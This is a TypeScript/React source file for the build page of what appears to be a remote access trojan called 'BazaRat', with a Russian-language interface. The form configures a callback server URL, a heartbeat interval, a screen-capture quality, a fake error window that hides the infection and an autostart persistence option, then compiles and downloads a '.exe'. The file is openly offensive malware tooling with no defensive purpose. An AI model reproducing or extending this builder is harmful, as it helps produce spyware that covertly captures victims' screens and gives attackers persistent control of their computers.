import { useEffect, useState } from "react";
import { get, post } from "../api/http";
import { Glass } from "../components/Glass";

type Job = { id: string; status: string; progress: number; log: string; artifact_name?: string; size?: number };

export default function BuildFactory() {
  const [form, setForm] = useState({
    server_url: location.origin,
    name: "BazaRat",
    fake_error: true,
    persistence: false,
    heartbeat: 30,
    screen_quality: 65,
  });
  const [job, setJob] = useState<Job | null>(null);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    if (!job || job.status === "success" || job.status === "failed") return;
    const id = setInterval(async () => {
      const next = await get<Job>(`/build/${job.id}`).catch(() => null);
      if (next) setJob(next);
    }, 1200);
    return () => clearInterval(id);
  }, [job]);

  const submit = async (e: React.FormEvent) => {
    e.preventDefault();
    setError(null);
    try {
      const res = await post<{ job_id: string }>("/build", form);
      setJob({ id: res.job_id, status: "queued", progress: 0, log: "" });
    } catch (err) {
      setError(err instanceof Error ? err.message : "ошибка");
    }
  };

  const download = () => {
    if (job) window.open(`/api/build/${job.id}/download`, "_blank");
  };

  return (
    <div className="grid gap-4 lg:grid-cols-2">
      <Glass className="p-5">
        <h1 className="mb-4 text-lg font-medium neon-text">Сборка</h1>
        <form onSubmit={submit} className="space-y-3">
          <label className="block text-xs text-zinc-400">
            URL сервера
            <input className="field mt-1" value={form.server_url} onChange={(e) => setForm({ ...form, server_url: e.target.value })} required />
          </label>
          <div className="grid grid-cols-2 gap-3">
            <label className="block text-xs text-zinc-400">
              Имя
              <input className="field mt-1" value={form.name} onChange={(e) => setForm({ ...form, name: e.target.value })} />
            </label>
            <label className="block text-xs text-zinc-400">
              Heartbeat, с
              <input className="field mt-1" type="number" min={10} value={form.heartbeat} onChange={(e) => setForm({ ...form, heartbeat: Number(e.target.value) })} />
            </label>
          </div>
          <label className="block text-xs text-zinc-400">
            Качество кадра
            <input className="mt-1 w-full accent-neon" type="range" min={10} max={95} value={form.screen_quality} onChange={(e) => setForm({ ...form, screen_quality: Number(e.target.value) })} />
          </label>
          <label className="flex items-center gap-2 text-xs"><input type="checkbox" checked={form.fake_error} onChange={(e) => setForm({ ...form, fake_error: e.target.checked })} /> фейковое окно ошибки</label>
          <label className="flex items-center gap-2 text-xs"><input type="checkbox" checked={form.persistence} onChange={(e) => setForm({ ...form, persistence: e.target.checked })} /> автозапуск</label>
          {error && <p className="text-xs text-rose-400">{error}</p>}
          <button className="btn-neon w-full" disabled={!!job && job.status !== "success" && job.status !== "failed"}>Собрать .exe</button>
        </form>
      </Glass>

      <Glass className="flex flex-col p-5">
        <div className="mb-3 flex items-center gap-3 text-xs">
          <span className="text-zinc-400">Статус:</span>
          <span className={job?.status === "failed" ? "text-rose-400" : "text-emerald-400"}>{job?.status ?? "—"}</span>
          {job?.status === "success" && <button className="btn ml-auto py-1" onClick={download}>Скачать {job.artifact_name}</button>}
        </div>
        <div className="mb-3 h-2 overflow-hidden rounded-full bg-white/10">
          <div className="h-full bg-gradient-to-r from-neon to-cyan transition-all" style={{ width: `${job?.progress ?? 0}%` }} />
        </div>
        <pre className="max-h-[52vh] flex-1 overflow-auto rounded-xl bg-black/50 p-3 font-mono text-[11px] leading-relaxed text-zinc-400">
          {job?.log || "лог появится после запуска"}
        </pre>
      </Glass>
    </div>
  );
}
